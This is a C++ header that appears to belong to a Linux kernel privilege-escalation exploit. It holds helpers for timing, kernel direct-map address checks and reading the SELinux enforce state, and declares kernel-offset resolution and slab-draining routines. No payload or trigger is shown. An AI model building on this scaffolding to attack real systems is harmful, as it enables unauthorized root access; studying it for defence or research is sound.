#ifndef LSPRIVILEGE_EXPLOIT_OPS_HPP
#define LSPRIVILEGE_EXPLOIT_OPS_HPP

#include "common.h"
#include "support/status.hpp"

#include <array>

namespace lsprivilege::attack {
    inline struct timespec &exploit_t0(void) {
        static struct timespec t0;
        return t0;
    }

    inline void timer_reset(void) {
        clock_gettime(CLOCK_MONOTONIC, &exploit_t0());
    }

    inline double timer_ms(void) {
        return lsprivilege::runtime_time::runtime_elapsed_ms(&exploit_t0());
    }

    inline int32_t in_direct_map(uintptr_t target) {
        return target > lsprivilege::kernel::DIRECT_MAP_BASE &&
               target < lsprivilege::kernel::g_direct_map_end;
    }

    inline int32_t check_selinux_off(void) {
        lsprivilege::support::UniqueFd efd(open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC));
        if (!efd.valid()) return 0;
        std::array<char, 4> b{};
        read(efd.get(), b.data(), b.size());
        return b[0] == '0';
    }

    inline int32_t enforce_readable(void) {
        lsprivilege::support::UniqueFd efd(open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC));
        return efd.valid() ? 1 : 0;
    }

    void resolve_profile_addresses(void);
    void install_profile(const struct lsprivilege::profile::kernel_offsets &decoded);
    void slab_drain(void);

    inline void timer_mark(const char *label) {
        pr_info("[T+%.0fms] %s\n", timer_ms(), label);
        lsprivilege::support::log_sync();
    }
}

#endif
